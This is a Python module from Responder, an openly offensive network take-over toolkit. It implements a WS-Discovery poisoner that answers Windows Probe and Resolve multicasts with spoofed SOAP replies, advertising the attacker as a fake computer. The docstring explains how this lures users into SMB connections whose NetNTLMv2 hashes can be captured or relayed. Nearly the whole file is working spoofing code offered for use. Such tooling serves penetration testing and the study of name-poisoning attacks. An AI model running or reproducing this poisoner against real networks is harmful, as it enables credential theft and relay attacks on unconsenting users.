#!/usr/bin/env python
# This file is part of Responder, a network take-over set of tools
# created and maintained by Laurent Gaffie.
# email: laurent.gaffie@gmail.com
# This program is free software: you can redistribute it and/or modify
# it under the terms of the GNU General Public License as published by
# the Free Software Foundation, either version 3 of the License, or
# (at your option) any later version.
#
# This program is distributed in the hope that it will be useful,
# but WITHOUT ANY WARRANTY; without even the implied warranty of
# MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
# GNU General Public License for more details.
#
# You should have received a copy of the GNU General Public License
# along with this program.  If not, see <http://www.gnu.org/licenses/>.
"""
WS-Discovery (WSD) Poisoner - SOAP-over-UDP on 3702 (WS-Discovery 1.1, OASIS 2009)

Windows "Function Discovery" (the Network view in Explorer, printer/device
discovery) locates hosts by multicasting WS-Discovery Probe / Resolve messages
to 239.255.255.250:3702 (IPv4) and [ff02::c]:3702 (IPv6). This poisoner answers
those with a spoofed ProbeMatch / ResolveMatch advertising the attacker as a
device (wsdp:Device pub:Computer), so a fake computer shows up in the victim's
network and its device-metadata transport address (XAddrs) points back at us.

The XAddrs points at http://<attacker>:5357/<uuid>/ -- the standard WSDAPI
metadata port -- and Responder's HTTP server is started on TCP 5357 when WSD is
enabled and NTLM-challenges that fetch. But the WS-Transfer Get is performed
ANONYMOUSLY by the client's Function Discovery service (not the logged-in user),
so 5357 does not reliably capture a user's NetNTLM hash and there is no inbound
auth to relay. WSD's real (interaction-dependent) hash path is the fake
pub:Computer: it shows in Explorer's Network view, and if a user opens it,
Explorer connects over SMB -> NetNTLMv2 (relayable) -- resolving that computer
rides on the LLMNR/NBT-NS/mDNS poisoners. There is no zero-click capture here;
for automatic NetNTLMv2 use those name poisoners directly.

Disabled by default. Enable with --wsd (or WSD = On in Responder.conf).
"""
import re
import sys
import uuid
import time
from utils import *

if (sys.version_info > (3, 0)):
	from socketserver import BaseRequestHandler
else:
	from SocketServer import BaseRequestHandler

# Should we answer over IPv6 too?
Have_IPv6 = settings.Config.IPv6

# WS-Discovery 1.1 (OASIS 2009) - the version modern Windows speaks.
WSD_NS_DISCOVERY = 'http://docs.oasis-open.org/ws-dd/ns/discovery/2009/01'
WSD_ACTION_PROBEMATCHES   = WSD_NS_DISCOVERY + '/ProbeMatches'
WSD_ACTION_RESOLVEMATCHES = WSD_NS_DISCOVERY + '/ResolveMatches'

# Anonymous WS-Addressing role - the [reply endpoint] Windows probes default to.
WSA_ANONYMOUS = 'http://www.w3.org/2005/08/addressing/role/anonymous'

# TCP port our spoofed device advertises for metadata (standard Windows WSDAPI).
WSD_METADATA_PORT = 5357

# Stable identity for the fake device for the life of this run.
WSD_DEVICE_UUID = str(uuid.uuid4())
_wsd_instance_id = str(int(time.time()))
_wsd_msg_counter = [0]


def _extract(tag, data):
	# Dependency-free: text of the first <ns:tag ...>...</ns:tag> (namespace prefix ignored).
	m = re.search(r'<(?:\w+:)?%s\b[^>]*>(.*?)</(?:\w+:)?%s>' % (tag, tag), data, re.DOTALL)
	return m.group(1).strip() if m else ''


def _build_match(matches_tag, match_tag, match_action, relates_to, xaddr):
	_wsd_msg_counter[0] += 1
	new_msgid = 'urn:uuid:' + str(uuid.uuid4())
	return (
		'<?xml version="1.0" encoding="utf-8"?>'
		'<soap:Envelope '
		'xmlns:soap="http://www.w3.org/2003/05/soap-envelope" '
		'xmlns:wsa="http://www.w3.org/2005/08/addressing" '
		'xmlns:wsd="http://docs.oasis-open.org/ws-dd/ns/discovery/2009/01" '
		'xmlns:wsdp="http://schemas.xmlsoap.org/ws/2006/02/devprof" '
		'xmlns:pub="http://schemas.microsoft.com/windows/pub/2005/07">'
		'<soap:Header>'
		'<wsa:To>%s</wsa:To>'
		'<wsa:Action>%s</wsa:Action>'
		'<wsa:MessageID>%s</wsa:MessageID>'
		'<wsa:RelatesTo>%s</wsa:RelatesTo>'
		'<wsd:AppSequence InstanceId="%s" MessageNumber="%d"></wsd:AppSequence>'
		'</soap:Header>'
		'<soap:Body>'
		'<wsd:%s>'
		'<wsd:%s>'
		'<wsa:EndpointReference><wsa:Address>urn:uuid:%s</wsa:Address></wsa:EndpointReference>'
		'<wsd:Types>wsdp:Device pub:Computer</wsd:Types>'
		'<wsd:Scopes></wsd:Scopes>'
		'<wsd:XAddrs>%s</wsd:XAddrs>'
		'<wsd:MetadataVersion>1</wsd:MetadataVersion>'
		'</wsd:%s>'
		'</wsd:%s>'
		'</soap:Body>'
		'</soap:Envelope>'
	) % (WSA_ANONYMOUS, match_action, new_msgid, relates_to, _wsd_instance_id,
	     _wsd_msg_counter[0], matches_tag, match_tag, WSD_DEVICE_UUID, xaddr,
	     match_tag, matches_tag)


class WSD(BaseRequestHandler):  # WS-Discovery Server class
	def handle(self):
		try:
			data, soc = self.request
			data = data.decode('latin-1')
			client_ip = self.client_address[0].replace("::ffff:", "")

			action = _extract('Action', data)
			if not action:
				return

			if action.endswith('/Probe'):
				self.poison(data, soc, client_ip, 'Probe',
				            _extract('Types', data) or 'Probe',
				            WSD_ACTION_PROBEMATCHES, 'ProbeMatches', 'ProbeMatch')
			elif action.endswith('/Resolve'):
				target = re.search(r'urn:uuid:[0-9a-fA-F-]+', data)
				self.poison(data, soc, client_ip, 'Resolve',
				            target.group(0) if target else 'Resolve',
				            WSD_ACTION_RESOLVEMATCHES, 'ResolveMatches', 'ResolveMatch')
			elif action.endswith('/Hello') or action.endswith('/Bye'):
				# Device announcement / departure - recon only, never answered.
				if settings.Config.AnalyzeMode and not settings.Config.Quiet_Mode:
					kind = 'Hello' if action.endswith('/Hello') else 'Bye'
					print(text('[Analyze mode: WSD] %s announcement from %-15s' % (
						kind, color(client_ip, 3))))
		except:
			pass

	def poison(self, data, soc, client_ip, kind, req_label, match_action, matches_tag, match_tag):
		# Honour RespondTo / DontRespondTo allowlists.
		if RespondToThisIP(client_ip) is not True:
			return

		if settings.Config.AnalyzeMode:
			if not settings.Config.Quiet_Mode:
				print(text('[Analyze mode: WSD] %s by %-15s for %s, ignoring' % (
					kind, color(client_ip, 3), color(req_label, 3))))
			SavePoisonersToDb({
				'Poisoner': 'WSD',
				'SentToIp': self.client_address[0],
				'ForName': req_label,
				'AnalyzeMode': '1',
			})
			return

		# Per (client, request) MaxResponses budget.
		if not RecordPoisonedResponse(client_ip, req_label):
			return

		xaddr = 'http://%s:%d/%s/' % (RespondWithIP(), WSD_METADATA_PORT, WSD_DEVICE_UUID)
		Buffer = _build_match(matches_tag, match_tag, match_action,
		                      _extract('MessageID', data), xaddr)
		soc.sendto(NetworkSendBufferPython2or3(Buffer), self.client_address)

		if not settings.Config.Quiet_Mode:
			print(color('[*] [WSD] Poisoned %s answer sent to %-15s for %s' % (
				kind, client_ip, req_label), 2, 1))
		SavePoisonersToDb({
			'Poisoner': 'WSD',
			'SentToIp': self.client_address[0],
			'ForName': req_label,
			'AnalyzeMode': '0',
		})
